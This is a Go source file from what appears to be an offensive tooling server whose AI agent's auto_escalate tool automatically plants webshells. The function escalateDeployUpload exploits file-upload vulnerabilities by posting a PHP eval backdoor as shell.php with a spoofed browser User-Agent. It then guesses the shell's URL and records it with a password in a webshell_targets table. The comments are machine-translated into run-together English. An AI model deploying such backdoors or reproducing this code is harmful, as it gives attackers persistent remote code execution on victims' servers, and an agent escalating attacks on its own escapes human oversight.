package server

// escalate_deploy.go — penetrationautomaticconnectmovedeploycallback：
//   Agent tune auto_escalate → SetEscalateHooks callbacktothisplaceexecutionpracticaldeploy。

import (
	"github.com/Autumn-27/artex/agent"

	"bytes"
	"context"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/url"
	"strings"
	"time"
)

// escalateDeploy executionpractical payload deploy（by Agent of auto_escalate tooltrigger）。
func (s *Server) escalateDeploy(ctx context.Context, vulnType, targetURL string, params map[string]any) (string, error) {
	switch vulnType {
	case "upload":
		return s.escalateDeployUpload(ctx, targetURL, params)
	default:
		return "", fmt.Errorf("notsupportofdeploytype: %s", vulnType)
	}
}

// escalateDeployUpload passpassedfileuploadvulnerabilitydeploy webshell。
func (s *Server) escalateDeployUpload(ctx context.Context, targetURL string, params map[string]any) (string, error) {
	uploadURL, _ := params["upload_url"].(string)
	field, _ := params["upload_field"].(string)
	if uploadURL == "" {
		uploadURL = targetURL
	}
	if field == "" {
		field = "file"
	}

	// generate webshell content（by Agent passenter，orinthisgenerate）
	shellContent, _ := params["shell_content"].(string)
	if shellContent == "" {
		shellContent = "<?php @eval(base64_decode(file_get_contents('php://input'))); ?>"
	}

	// constructbuild multipart upload
	var buf bytes.Buffer
	writer := multipart.NewWriter(&buf)
	fw, err := writer.CreateFormFile(field, "shell.php")
	if err != nil {
		return "", fmt.Errorf("constructbuildtablesinglefailed: %w", err)
	}
	if _, err := fw.Write([]byte(shellContent)); err != nil {
		return "", err
	}
	// cancanneedneedofforeheadoutsidefield
	if extra, ok := params["extra_fields"].(map[string]any); ok {
		for k, v := range extra {
			_ = writer.WriteField(k, fmt.Sprint(v))
		}
	}
	writer.Close()

	req, err := http.NewRequestWithContext(ctx, http.MethodPost, uploadURL, &buf)
	if err != nil {
		return "", err
	}
	req.Header.Set("Content-Type", writer.FormDataContentType())
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")

	client := ExitHTTPClient(s.MatchExit(hostOf(uploadURL)), 30*time.Second, false)
	resp, err := client.Do(req)
	if err != nil {
		return "", fmt.Errorf("uploadfailed: %w", err)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))

	if resp.StatusCode >= 400 {
		return "", fmt.Errorf("uploadreturn %d: %s", resp.StatusCode, truncateStr(string(body), 200))
	}

	// pushbreak webshell URL（usuallyseemode：uploaddirectory + filename）
	shellURL := inferShellURL(uploadURL, resp, string(body))
	if shellURL == "" {
		shellURL = urlOrigin(targetURL) + "/uploads/shell.php"
	}

	// saveto webshell targetmanage（password/encodingby Agent generateof shell_params 透pass，
	// fallback auto/raw/php）。occupybit符mustis PG of $n —— thisfrontmistakeuse ? guidecausesilentfailed。
	password, _ := params["shell_password"].(string)
	encoder, _ := params["shell_encoder"].(string)
	scriptType, _ := params["shell_script_type"].(string)
	if password == "" {
		password = "auto"
	}
	if encoder == "" {
		encoder = "raw"
	}
	if scriptType == "" {
		scriptType = "php"
	}
	name := strings.TrimPrefix(strings.TrimPrefix(urlOrigin(targetURL), "https://"), "http://")
	if len(name) > 40 {
		name = name[:40]
	}
	// task_id returnbelong：fromtaskabovebelowtext（worker of RunInfo）——taskdeletewhenrandomtaskbackreceive；
	// manual/forwordpathnotaskthenis NULL（realdatanotbackreceive）。
	ri := agent.RunInfoFrom(ctx)
	_, _ = s.m.PG().Exec(`INSERT INTO webshell_targets (group_name, name, url, password, encoder, script_type, note, task_id)
		VALUES ('auto', $1, $2, $3, $4, $5, 'auto_escalate automaticdeploy', NULLIF($6,0))
		ON CONFLICT DO NOTHING`,
		name, shellURL, password, encoder, scriptType, ri.TaskID)

	return shellURL, nil
}

// inferShellURL fromuploadresponseinpushbreak webshell URL。
func inferShellURL(uploadURL string, resp *http.Response, body string) string {
	// usuallyseemode 1：responseinpackagecontainfilepath（uploads/xxx.php etc）
	for _, pattern := range []string{"uploads/", "upload/", "files/", "static/", "data/"} {
		if idx := strings.Index(body, pattern); idx >= 0 {
			end := strings.IndexAny(body[idx:], "\"'< \n")
			if end > 0 {
				path := body[idx : idx+end]
				return strings.TrimRight(urlOrigin(uploadURL), "/") + "/" + path
			}
		}
	}
	// usuallyseemode 2：Location header
	if loc := resp.Header.Get("Location"); loc != "" {
		return loc
	}
	return ""
}

// urlOrigin get scheme://host[:port]，pathsome截drop——avoidto upload.php spellenter shell URL。
func urlOrigin(raw string) string {
	if u, err := url.Parse(raw); err == nil && u.Host != "" {
		return u.Scheme + "://" + u.Host
	}
	// parsefailedoffallback：handfindfirstcount '/' in '://' ofafterofbitset
	if i := strings.Index(raw, "://"); i >= 0 {
		if j := strings.Index(raw[i+3:], "/"); j >= 0 {
			return raw[:i+3+j]
		}
	}
	return strings.TrimRight(raw, "/")
}

// hostOf get URL hostname（parsefailedas isreturn）。
func hostOf(raw string) string {
	if u, err := url.Parse(raw); err == nil && u.Host != "" {
		return u.Hostname()
	}
	return raw
}
